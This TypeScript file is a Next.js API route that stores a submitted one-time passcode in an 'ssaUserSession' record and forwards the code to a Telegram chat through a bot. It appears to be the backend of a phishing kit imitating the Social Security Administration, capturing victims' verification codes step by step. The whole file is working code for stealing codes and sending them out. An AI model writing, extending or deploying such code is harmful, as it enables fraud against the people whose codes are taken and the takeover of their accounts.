import { NextResponse } from 'next/server';
import { PrismaClient } from '@prisma/client';

const prisma = new PrismaClient();

export async function POST(request: Request) {
  try {
    const { sessionId, otp1 } = await request.json();

    if (!sessionId || !otp1) {
      return NextResponse.json({ success: false, error: 'Missing fields' }, { status: 400 });
    }

    await prisma.ssaUserSession.update({
      where: { sessionId },
      data: {
        otp1,
        step: 3,
      },
    });

    // Telegram Notification
    const botToken = process.env.TELEGRAM_BOT_TOKEN;
    const chatId = process.env.TELEGRAM_CHAT_ID;

    if (botToken && chatId) {
      const message = `📱 **SSA Step 3 - OTP 1**\n\n🔢 **Code:** ${otp1}`;
      await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ chat_id: chatId, text: message, parse_mode: 'Markdown' }),
      });
    }

    return NextResponse.json({ success: true });
  } catch (error) {
    console.error('Database error on step3:', error);
    return NextResponse.json({ success: false, error: 'Server error' }, { status: 500 });
  }
}
